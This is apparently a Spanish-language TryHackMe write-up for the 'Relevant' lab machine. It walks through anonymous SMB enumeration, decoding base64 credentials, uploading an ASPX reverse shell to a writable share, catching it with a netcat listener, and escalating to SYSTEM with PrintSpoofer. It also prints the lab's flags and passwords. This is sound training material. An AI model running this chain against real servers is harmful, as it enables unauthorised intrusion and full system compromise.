---
layout: writeup
title: "Relevant - TryHackMe"
excerpt: "Para resolver Relevant se enumeró un recurso SMB accesible sin autenticación que contenía credenciales en base64. Además, se identificaron permisos de escritura en el recurso compartido, lo que permitió subir una reverse shell ASPX y obtener acceso al sistema. Finalmente, se explotó el privilegio SeImpersonatePrivilege mediante PrintSpoofer para escalar privilegios a NT AUTHORITY\\SYSTEM."
date: 2026-04-04
classes: wide
header:
  teaser: /assets/images/thm-writeup-relevant/relevant_logo.png
  teaser_home_page: true
  icon: /assets/images/tryhackme.png
categories:
  - TryHackMe
tags:
  - Windows
  - SMB
  - IIS
  - File Upload
  - Reverse Shell
  - SeImpersonatePrivilege
---

![Logo Máquina Relevant](/assets/images/thm-writeup-relevant/relevant_logo.png)

Para resolver Relevant se enumeró un recurso SMB accesible sin autenticación que contenía credenciales en `base64`. Además, se identificaron permisos de escritura en el recurso compartido, lo que permitió subir una reverse shell ASPX y obtener acceso al sistema. Finalmente, se explotó el privilegio `SeImpersonatePrivilege` mediante PrintSpoofer para escalar privilegios a `NT AUTHORITY\SYSTEM`.

## Reconocimiento

Primero, realizamos un escaneo con Nmap para descubrir los puertos y servicios que están expuestos en la máquina.

```bash
nmap -p- --open -sVC --min-rate 5000 -n -Pn <IP victima>
```

![Escaneo puertos Nmap 1](/assets/images/thm-writeup-relevant/scanPorts1.png)

![Escaneo puertos Nmap 2](/assets/images/thm-writeup-relevant/scanPorts2.png)

Como podemos ver, nos ha reportado varios puertos abiertos, los más destacables son; el puerto 80 servidor HTTP Microsoft IIS, los puertos 139/445 de SMB (nos permiten compartir archivos por red), el puerto 3389 RDP y el puerto 49663 servidor HTTP Microsoft IIS.

## Enumeración

Una vez hemos comprobado qué puertos están abiertos y que se está ejecutando en ellos, vamos a indagar más.

Primero, los puertos 139 / 445 de SMB nos permite enumerar y acceder a recursos compartidos de la máquina víctima. Si accedemos a dichos recursos sin credenciales, podemos encontrar una carpeta llamada `nt4wrksv`.

```bash
smbclient -L //<IP victima>/ -N
```

![SMB Recursos](/assets/images/thm-writeup-relevant/smbRecursos.png)

Si accedemos a dicha carpeta compartida, podemos ver un archivo llamado `passwords.txt`. Nos lo podemos descargar para más tarde mirar su contenido. 

```bash
smbclient //<IP victima>/nt4wrksv -N

ls

get passwords.txt
```

![SMB Descarga Recurso](/assets/images/thm-writeup-relevant/smbDescargaRecurso.png)

Si accedemos al archivo descargado `passwords.txt`, podemos ver unas posibles credenciales, pero están cifradas.

![Archivo Passwords Credenciales](/assets/images/thm-writeup-relevant/archivoPasswordsCredenciales.png)

Parece que están cifradas con el algoritmo `base64`, con la ayuda de herramientas podemos intentar descifrarlas.

```bash
echo "Qm9iIC0gIVBAJCRXMHJEITEyMw==" | base64 -d > credentials.txt

echo "QmlsbCAtIEp1dzRubmFNNG40MjA2OTY5NjkhJCQk" | base64 -d >> credentials.txt

cat credentials.txt
```

![Base64 Descifrar](/assets/images/thm-writeup-relevant/base64Descifrar.png)

![Credenciales Base64](/assets/images/thm-writeup-relevant/credencialesBase64.png)

Nos ha dado unas posibles credenciales para poder acceder a la máquina víctima; `Bob - !P@$$W0rD!123` y `Bill - Juw4nnaM4n420696969!$$$`.

Además, vamos a comprobar si tenemos la posibilidad de subir archivos a través de dicho servicio SMB. Para ello, solo debemos de intentar crear un directorio llamado `test`.

```bash
mkdir test

dir
```

![Creación Directorio SMB](/assets/images/thm-writeup-relevant/creacionDirectorioSMB.png)

Como podemos ver, tenemos permisos de escritura en dicho directorio compartido. Esto puede ser una vía potencial para comprometer dicha máquina, especialmente si el recurso compartido está expuesto a través de un servidor web, ya que puede permitir la ejecución remota de código.

Segundo, el puerto 3389 RDP es un protocolo que nos permite acceder mediante una interfaz gráfica al equipo víctima, para acceder necesitamos credenciales válidas.

Por último, los puertos 80 y 49663 HTTP está corriendo un servidor Microsoft IIS. Si accedemos mediante el navegador a dichos servicio, podemos ver que son dos páginas por defecto de IIS. Parece que son idénticas y no contienen nada, ya que al hacer una enumeración de directorios y archivos no nos aparece nada.

```
http://<IP victima>/

http://<IP victima>:49663/
```

![Accesos IIS](/assets/images/thm-writeup-relevant/accesosIIS.png)

En este caso, vamos a volver a nuestros pasos para analizar todos los datos que hemos recogido. Si recordamos el archivo `passwords.txt` que descargamos, podemos ver que se encuentra en un directorio compartido llamado `nt4wrksv`. Esto quiere decir que es posible que se pueda acceder a estos recursos desde los servidores web. Si accedemos al recurso desde el servidor alojado en el puerto 49663, podemos ver el contenido de dicho archivo.

```
http://<IP victima>:49663/nt4wrksv/passwords.txt
```

![Acceso Passwords IIS](/assets/images/thm-writeup-relevant/accesoPasswordsIIS.png)

## Explotación

Teniendo todos los datos que hemos enumerado en la fase anterior, Primero, probamos con las credenciales obtenidas a acceder mediante el protocolo RDP, pero no nos deja acceder a la máquina víctima. 

Por tanto, vamos a ganar acceso mediante una reverse shell. Vamos a subir un archivo `.aspx`, ya que el servidor interpreta `ASP .NET`, que nos entable una conexión remota y nos proporcione una shell. 

Para ello, existe un repositorio que nos proporciona dicha reverse shell, el archivo se llama `shell.aspx`.

```
https://github.com/borjmz/aspx-reverse-shell
```

![Github Reverse Shell](/assets/images/thm-writeup-relevant/githubReverseShell.png)

Una vez lo tengamos descargado, tenemos que modificarlo para que nos entable la reverse shell correctamente. Solo debemos de especificar el puerto y la ip de la máquina atacante.

```bash
nano shell.aspx
```

![Modificación Reverse Shell](/assets/images/thm-writeup-relevant/modificacionReverseShell.png)

Por último solo tenemos que subir el archivo `shell.aspx` desde el servicio SMB al que teníamos permisos de escritura.

```bash
put shell.aspx

dir
```

![Subida Reverse Shell](/assets/images/thm-writeup-relevant/subidaReverseShell.png)

Una vez subido el archivo, solo debemos de ponernos en escucha por el puerto especificado (***4444***).

```bash
rlwrap nc -lvnp 4444
```

![Netcat Escuchando](/assets/images/thm-writeup-relevant/netcatEscuchando.png)

Por último, accedemos a dicho recurso mediante el servidor Microsoft IIS. Esto ejecutará la reverse shell y nos entablará dicha conexión por el puerto al que estamos escuchando.

```
http://<IP victima>:49663/nt4wrksv/shell.aspx
```

![Acceso Shell IIS](/assets/images/thm-writeup-relevant/accesoShellIIS.png)

![Reverse Shell](/assets/images/thm-writeup-relevant/reverseShell.png)

Con esto hemos ganado acceso a la máquina víctima con el usuario `iis apppool\defaultapppool`, y podemos acceder a la flag de usuario que se encuentra en el directorio `C:\Users\bob\Desktop\user.txt`.

```
THM{fdk4ka34vk346ksxfr21tg789ktf45}
```

![Flag Usuario](/assets/images/thm-writeup-relevant/flagUsuario.png)

## Post-explotación

Ahora que tenemos acceso a la máquina víctima, solo debemos de elevar privilegios hacia el usuario `NT AUTHORITY\SYSTEM`. Analizando un poco más la máquina, podemos ver que tenemos privilegios de `SeImpersonatePrivilege`.

```bash
whoami /priv
```

![Privilegios Usuario](/assets/images/thm-writeup-relevant/privilegiosUsuario.png)

Este privilegio permite a un proceso suplantar la identidad de otro usuario tras autenticarse, lo que puede ser aprovechado para escalar privilegios. En entornos Windows, es común explotar este permiso mediante técnicas como *token impersonation*, utilizando herramientas como **Juicy Potato** o **PrintSpoofer**, que permiten obtener una shell con privilegios de `NT AUTHORITY\SYSTEM`.

Utilizaremos la herramienta ***PrintSpoofer*** para explotar dicho privilegio. Para ello, nos descargamos la herramienta a través del enlace al repositorio de GitHub. Nos descargamos el archivo `PrintSpoofer64.exe` para la arquitectura `x64` para que funcione correctamente en dicha máquina.

```
https://github.com/itm4n/PrintSpoofer/releases/tag/v1.0
```

![Descarga PrintSpoofer64](/assets/images/thm-writeup-relevant/descargaPrintSpoofer64.png)

Ahora, subimos dicha herramienta a través del servicio SMB, como hicimos para entablar dicha reverse shell.

```bash
put PrintSpoofer64.exe

dir
```

![Subida PrintSpoofer64](/assets/images/thm-writeup-relevant/subidaPrintSpoofer64.png)

Estos recursos se encuentran en la ruta `C:\inetpub\wwwroot\nt4wrksv`.

![Directorio SMB](/assets/images/thm-writeup-relevant/directorioSMB.png)

Ejecutamos dicha herramienta `PrintSpoofer64.exe`, esto aprovechará dichos privilegios y nos proporcionará dicha shell con permisos de `NT AUTHORITY\SYSTEM`, es decir, somos Administradores.

```bash
PrintSpoofer64.exe -i -c powershell
```

![PowerShell Administrador](/assets/images/thm-writeup-relevant/powershellAdministrador.png)

Por último, podemos acceder a la flag de Administrador en el directorio `C:\Users\Administrator\Desktop\root.txt`.

```
THM{1fk5kf469devly1gl320zafgl345pv}
```

![Flag Root](/assets/images/thm-writeup-relevant/flagRoot.png)

## Conclusión

En esta máquina se identificó un recurso SMB accesible sin autenticación que exponía información sensible mediante credenciales en `base64`. Aunque estas no fueron válidas para acceder al sistema, evidencian una mala gestión de la información. Además, se detectaron permisos de escritura en el recurso compartido, lo que permitió subir una reverse shell ASPX y obtener acceso al sistema. Finalmente, se aprovechó el privilegio `SeImpersonatePrivilege` mediante ***PrintSpoofer*** para escalar privilegios hasta `NT AUTHORITY\SYSTEM`, comprometiendo completamente la máquina.